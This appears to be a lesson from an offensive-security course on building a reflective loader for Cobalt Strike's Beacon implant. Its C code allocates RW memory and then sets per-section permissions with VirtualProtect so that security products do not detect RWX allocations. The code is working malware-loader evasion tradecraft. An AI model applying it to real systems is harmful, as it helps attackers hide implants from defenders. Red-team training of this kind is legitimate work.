# Removing RWX memory

The basic loader from the previous lesson allocates a single RWX memory region for Beacon, which is not good OPSEC.

![image](image removed)

Lots of security products will alert on RWX memory allocations, unless they're in expected processes like PowerShell.  Instead, we would like to allocate RW memory and then change the permissions based on the characteristics of each DLL section.

Start by adding a DFR reference for VirtualProtect, as this API is used to change the protection of a memory region.

```c
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$VirtualProtect ( LPVOID, SIZE_T, DWORD, PDWORD );
```

Then write a function that will loop over each DLL section, look at the section header's characteristics, and set the memory for that section to the correct permissions.

```c
void fix_section_permissions ( DLLDATA * dll, char * src, char * dst )
{
    DWORD                  section_count = dll->NtHeaders->FileHeader.NumberOfSections;
    IMAGE_SECTION_HEADER * section_hdr   = NULL;
    void                 * section_dst   = NULL;
    DWORD                  section_size  = 0;
    DWORD                  new_protect   = 0;
    DWORD                  old_protect   = 0;

    section_hdr  = ( IMAGE_SECTION_HEADER * ) PTR_OFFSET ( dll->OptionalHeader, dll->NtHeaders->FileHeader.SizeOfOptionalHeader );

    for ( int i = 0; i < section_count; i++ )
    {
        section_dst  = dst + section_hdr->VirtualAddress;
        section_size = section_hdr->SizeOfRawData;

        if ( section_hdr->Characteristics & IMAGE_SCN_MEM_WRITE ) {
            new_protect = PAGE_WRITECOPY;
        }
        if ( section_hdr->Characteristics & IMAGE_SCN_MEM_READ ) {
            new_protect = PAGE_READONLY;
        }
        if ( ( section_hdr->Characteristics & IMAGE_SCN_MEM_READ ) && ( section_hdr->Characteristics & IMAGE_SCN_MEM_WRITE ) ) {
            new_protect = PAGE_READWRITE;
        }
        if ( section_hdr->Characteristics & IMAGE_SCN_MEM_EXECUTE ) {
            new_protect = PAGE_EXECUTE;
        }
        if ( ( section_hdr->Characteristics & IMAGE_SCN_MEM_EXECUTE ) && ( section_hdr->Characteristics & IMAGE_SCN_MEM_WRITE ) ) {
            new_protect = PAGE_EXECUTE_WRITECOPY;
        }
        if ( ( section_hdr->Characteristics & IMAGE_SCN_MEM_EXECUTE ) && ( section_hdr->Characteristics & IMAGE_SCN_MEM_READ ) ) {
            new_protect = PAGE_EXECUTE_READ;
        }
        if ( ( section_hdr->Characteristics & IMAGE_SCN_MEM_READ ) && ( section_hdr->Characteristics & IMAGE_SCN_MEM_WRITE ) && ( section_hdr->Characteristics & IMAGE_SCN_MEM_EXECUTE ) ) {
            new_protect = PAGE_EXECUTE_READWRITE;
        }

        /* set new permission */
        KERNEL32$VirtualProtect ( section_dst, section_size, new_protect, &old_protect );

        /* advance to section */
        section_hdr++;
    }
}
```

Change the call to VirtualAlloc so that it allocates RW memory, rather than RWX:

```c
char * dll_dst = KERNEL32$VirtualAlloc ( NULL, SizeOfDLL ( &dll_data ), MEM_COMMIT | MEM_RESERVE | MEM_TOP_DOWN, PAGE_READWRITE );
```

Load the DLL as normal but call _fix_section_permissions_ after the DLL's imports have been processed:

```c
/* process the imports */
ProcessImports ( &funcs, &dll_data, dll_dst );

/* fix section permissions */
fix_section_permissions ( &dll_data, dll_src, dll_dst );
```

That's all we have to do - no changes are needed to the specification file.

![image](image removed)
